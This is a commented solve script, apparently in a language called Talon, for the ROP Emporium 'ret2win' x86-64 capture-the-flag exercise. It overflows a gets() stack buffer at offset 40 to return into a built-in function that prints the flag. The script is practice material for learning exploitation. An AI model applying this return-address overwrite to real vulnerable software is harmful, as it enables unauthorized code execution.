# ret2win (ROP Emporium, x86-64) solved in Talon.
#
# The program asks for a name and reads it with gets() into a 32-byte buffer on
# the stack. Anything longer runs past the buffer and over the saved frame
# pointer, so the value written 40 bytes in becomes the return address.
#
# The binary ships a function called ret2win() whose own code runs
# `system("cat flag.txt")`, so the exploit is a return into it. The exploit
# block finds that function, aligns the stack for it, and builds the payload.
#
# Run it from the repository root on Linux:
#   talon run examples/ctf/ret2win/solve.talon

exploit "./examples/ctf/ret2win/ret2win":
    goal: shell
    offset: 40
end

# Deliver it. The program prints a prompt, then reads one line.
let p = process("./ret2win", cwd: "./examples/ctf/ret2win")
recvuntil(p, b"> ")
sendline(p, exploit.payload)

# ret2win() runs `cat flag.txt`, so the flag arrives on the same pipe. The
# flag file ends with a closing brace, which is where this read stops.
let output = recvuntil(p, b"}")
print(str(output))
